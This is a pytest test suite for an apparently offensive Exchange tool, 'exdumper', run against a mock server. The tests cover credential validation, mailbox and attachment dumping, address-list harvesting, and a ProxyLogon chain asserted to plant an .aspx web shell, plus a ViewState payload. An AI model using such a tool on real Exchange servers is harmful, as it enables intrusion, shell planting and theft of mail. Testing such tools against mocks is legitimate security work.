"""End-to-end tests against the mock Exchange server."""

from __future__ import annotations

import json

import pytest
from click.testing import CliRunner

from exdumper.cli import main

from .mock_exchange import PASSWORD, USER, start_server


@pytest.fixture()
def exchange(tmp_path):
    web_root = tmp_path / "webroot"
    web_root.mkdir()
    server, state, url = start_server(str(web_root))
    yield url, state, tmp_path
    server.shutdown()
    server.server_close()


def run(args):
    result = CliRunner().invoke(main, args, catch_exceptions=False)
    assert result.exit_code == 0, result.output
    return result.output


def test_scan(exchange):
    url, _state, tmp_path = exchange
    output = run(["-t", url, "-o", str(tmp_path / "out"), "--json", "scan"])
    payload = json.loads(output)
    assert payload["version"]["build"] == "15.2.1258.12"
    assert payload["capabilities"]["ews"] is True
    assert payload["capabilities"]["owa"] is True
    assert payload["cve_hints"]["CVE-2021-26855"] is False  # 15.2.1258 > fixed


def test_validate_ews(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "validate", "--protocols", "ews",
        ]
    )
    assert "credentials accepted" in output


def test_validate_owa(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "validate", "--protocols", "owa",
        ]
    )
    assert "credentials accepted" in output


def test_validate_rejects_wrong_password(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", "wrong",
            "-o", str(tmp_path / "out"),
            "validate", "--protocols", "owa,ews",
        ]
    )
    assert "credentials accepted" not in output


def test_mailbox_dump(exchange):
    url, _state, tmp_path = exchange
    out = tmp_path / "out"
    run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(out),
            "mailbox", "dump", "--limit", "5",
        ]
    )
    index = list(out.glob("*/mailbox/index.json"))
    assert index, "no mailbox index produced"
    entries = json.loads(index[0].read_text())
    assert entries and entries[0]["subject"] == "Quarterly numbers"
    eml = list(out.glob("*/mailbox/**/*.eml"))
    assert eml, "no EML written"
    assert b"numbers.csv" in eml[0].read_bytes()
    attachments = list(out.glob("*/mailbox/**/attachments/**/*.csv"))
    assert attachments, "attachment not extracted"
    assert attachments[0].read_bytes().startswith(b"a,b,c")


def test_gal(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "--json", "gal",
        ]
    )
    payload = json.loads(output)
    assert any(entry["email"] == "alice@corp.local" for entry in payload)


def test_rules_list(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "mailbox", "rules", "--action", "list",
        ]
    )
    assert "Inbox rules" in output


def test_autodiscover(exchange):
    url, _state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "--json", "autodiscover", "--email", "alice@corp.local",
        ]
    )
    payload = json.loads(output)
    assert payload["legacy_dn"].startswith("/o=CORP")
    assert payload["server"] == "EXCH01.corp.local"


def test_proxylogon_chain(exchange):
    url, state, tmp_path = exchange
    output = run(
        [
            "-t", url,
            "-o", str(tmp_path / "out"),
            "--json",
            "exploit", "proxylogon", "--email", "alice@corp.local",
        ]
    )
    payload = json.loads(output)
    assert payload["success"] is True, payload
    assert payload["data"]["sid"].startswith("S-1-5-21-")
    assert payload["data"]["shell_url"].endswith(".aspx")
    assert payload["data"]["verified"] is True
    assert state.shells, "shell was not written on the server"

    cookies = " ".join(request["headers"].get("Cookie", "") for request in state.requests)
    assert "proxyLogon.ecp" in cookies
    assert "DDIService.svc/SetObject" in cookies
    assert "ResetOABVirtualDirectory" in cookies


def test_viewstate_payload_is_delivered(exchange):
    url, state, tmp_path = exchange
    run(
        [
            "-t", url,
            "-u", f"CORP\\{USER}",
            "-p", PASSWORD,
            "-o", str(tmp_path / "out"),
            "exploit", "viewstate",
        ]
    )
    assert any(
        "__VIEWSTATE" in request["path"] and "B97B4E27" in request["path"]
        for request in state.requests
    )
